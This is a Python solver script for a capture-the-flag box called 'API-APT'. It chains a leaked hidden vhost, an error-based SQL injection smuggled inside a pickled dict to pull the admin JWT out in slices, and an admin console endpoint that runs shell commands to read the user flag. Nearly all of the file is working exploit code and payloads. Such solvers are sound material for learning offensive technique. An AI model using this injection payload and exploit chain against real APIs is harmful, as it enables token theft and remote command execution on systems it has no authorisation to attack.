#!/usr/bin/env python3
"""Solver for API-APT (user flag).

The box fronts an API behind nginx. The default landing page is a ransomware
note that leaks a hidden C2 vhost (`<40-hex>.hacked`); the API only answers on
that Host. From there:

1. POST /api/install_rat -> a `victim` JWT.
2. POST /api/fingerprint takes a base64 pickle. Dangerous opcodes are filtered
   (no pickle RCE), but the unpickled dict's string values are f-string-spliced
   straight into an INSERT -> SQL injection. We send an opcode-safe pickled dict
   whose first field is an error-based payload (updatexml) that exfiltrates the
   stored `admin` JWT 31 chars at a time from the 500 error detail.
3. POST /api/console is admin-only and runs subprocess.run(shell=True); with the
   admin JWT we run commands as `legion` and read the user flag.

Usage:
    python3 solve.py                 # local instance on 127.0.0.1:22031
    python3 solve.py HOST PORT       # remote instance
"""

import base64
import pickle
import re
import sys

import requests

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22031
BASE = f"http://{HOST}:{PORT}"


def main():
    session = requests.Session()

    # The ransomware landing page leaks the hidden API vhost.
    landing = session.get(f"{BASE}/").text
    vhost = re.search(r"[0-9a-f]{40}\.hacked", landing).group(0)
    headers = {"Host": vhost}
    print(f"vhost: {vhost}")

    token = session.post(
        f"{BASE}/api/install_rat",
        headers=headers,
        json={"ip": "1.2.3.4", "timestamp": 1, "machine_id": "0" * 32},
    ).json()["token"]

    def leak(offset):
        # Error-based SQLi: rewrite the INSERT's VALUES list so one column is an
        # updatexml() whose XPATH error echoes a slice of the admin JWT.
        payload = (
            f"x',(select updatexml(1,concat(0x7e,(select substring(token,{offset},31) "
            "from JWTs where role=0x61646d696e limit 1)),1)),'x','x','x')-- -"
        )
        fingerprint = {
            "FINGERPRINT_ID": payload,
            "TIMESTAMP": "1",
            "OS_VERSION": "x",
            "DESKTOP_USERNAME": "x",
            "DESKTOP_HASH": "x",
        }
        blob = base64.b64encode(pickle.dumps(fingerprint, protocol=0)).decode()
        resp = session.post(
            f"{BASE}/api/fingerprint",
            headers={**headers, "Authorization": f"Bearer {token}"},
            json={"id": 1, "data": blob},
        )
        match = re.search(r"~([^']*)", resp.json().get("detail", ""))
        return match.group(1) if match else ""

    admin = ""
    offset = 1
    while chunk := leak(offset):
        admin += chunk
        offset += 31
        if len(chunk) < 31:
            break
    print(f"admin JWT: {admin}")

    def run(cmd):
        resp = session.post(
            f"{BASE}/api/console",
            headers={**headers, "Authorization": f"Bearer {admin}"},
            json={"cmd": cmd},
        ).json()
        return resp.get("output", resp.get("stdout", "") + resp.get("stderr", ""))

    print(f"shell as: {run('whoami').strip()}")
    flag = run("cat /home/legion/user.txt")
    match = re.search(r"CYBLTZ2026\{[^}]*\}", flag)
    print(match.group(0) if match else flag.strip())


if __name__ == "__main__":
    main()
